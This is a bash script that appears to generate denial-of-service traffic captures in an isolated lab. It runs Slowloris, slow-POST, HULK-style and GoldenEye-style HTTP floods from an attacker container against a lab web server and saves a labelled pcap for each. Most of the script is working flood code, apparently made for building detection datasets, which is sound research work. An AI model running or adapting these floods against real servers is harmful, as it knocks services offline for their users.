#!/usr/bin/env bash
# Combined DoS captures: Slowloris, Slowhttptest, HulkFlood, GoldenEye -- all four against
# server-a (web.corp.lab, 10.10.10.10), from the attacker container, captured on r1's
# servers-facing interface. Kept as one file since all four share the same victim; each still
# writes its own separately-labelled pcap.
#   slowloris    -> slowhttptest -H  (slow headers, holds connections open)
#   slowhttptest -> slowhttptest -B  (slow POST body / R-U-Dead-Yet)
#   hulk         -> HTTP GET flood, randomized query string + User-Agent per request
#   goldeneye    -> HTTP/1.1 keep-alive flood, randomized GET/POST + cache-busting headers
# Isolated lab only: internal networks, the lab's own container as the target, bounded run for
# every attack (fixed durations/connection counts, curl --max-time per request).
# Usage: lab/attacks/dos_attacks.sh <prefix> [flood_duration_s] [flood_workers]
#   -> writes lab/captures/<prefix>_{slowloris,slowhttptest,hulk,goldeneye}.pcap
set -euo pipefail
source "$(dirname "$0")/lib_capture.sh"
prefix="$1"
duration="${2:-30}"
workers="${3:-20}"
victim=10.10.10.10
init_capture
pick_attacker

echo "== Slowloris: slowhttptest -H (slow headers), 500 connections, 40s =="
start_capture "${prefix}_slowloris"
$compose exec -T "$attacker" slowhttptest -c 500 -H -i 10 -r 100 -t GET \
  -u "https://$victim/" -x 24 -p 5 -l 40 || true
stop_capture "${prefix}_slowloris"

echo "== Slowhttptest: slowhttptest -B (slow POST body / R-U-Dead-Yet), 500 connections, 40s =="
start_capture "${prefix}_slowhttptest"
$compose exec -T "$attacker" slowhttptest -c 500 -B -i 10 -r 100 -s 8192 -t POST \
  -u "https://$victim/" -x 24 -p 5 -l 40 || true
stop_capture "${prefix}_slowhttptest"

echo "== HulkFlood: HTTP GET flood, $workers workers, ${duration}s =="
start_capture "${prefix}_hulk"
$compose exec -T "$attacker" bash -c '
  end=$(( $(date +%s) + '"$duration"' ))
  for i in $(seq '"$workers"'); do
    ( while [ "$(date +%s)" -lt "$end" ]; do
        curl -sk --max-time 2 -o /dev/null \
          -A "Mozilla/5.0 (X$RANDOM) HULK/$RANDOM" \
          "https://'"$victim"'/index.html?x=$RANDOM-$RANDOM" || true
      done ) &
  done
  wait
' || true
stop_capture "${prefix}_hulk"

echo "== GoldenEye: HTTP keep-alive flood, $workers workers, ${duration}s =="
start_capture "${prefix}_goldeneye"
$compose exec -T "$attacker" bash -c '
  ua_list=(
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) GoldenEye/$RANDOM"
    "Mozilla/5.0 (X11; Linux x86_64) GoldenEye/$RANDOM"
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15) GoldenEye/$RANDOM"
  )
  end=$(( $(date +%s) + '"$duration"' ))
  for i in $(seq '"$workers"'); do
    ( while [ "$(date +%s)" -lt "$end" ]; do
        ua="${ua_list[$((RANDOM % ${#ua_list[@]}))]}"
        curl -sk --http1.1 --max-time 2 -o /dev/null \
          -H "Connection: keep-alive" \
          -H "Cache-Control: no-cache" \
          -H "Accept: text/html,application/xhtml+xml,*/*" \
          -A "$ua" \
          --keepalive-time 1 \
          "https://'"$victim"'/?x=$RANDOM-$RANDOM" \
          "https://'"$victim"'/index.html?y=$RANDOM-$RANDOM" \
          --next \
          "https://'"$victim"'/?z=$RANDOM-$RANDOM" || true
      done ) &
  done
  wait
' || true
stop_capture "${prefix}_goldeneye"

echo "done: lab/captures/${prefix}_{slowloris,slowhttptest,hulk,goldeneye}.pcap"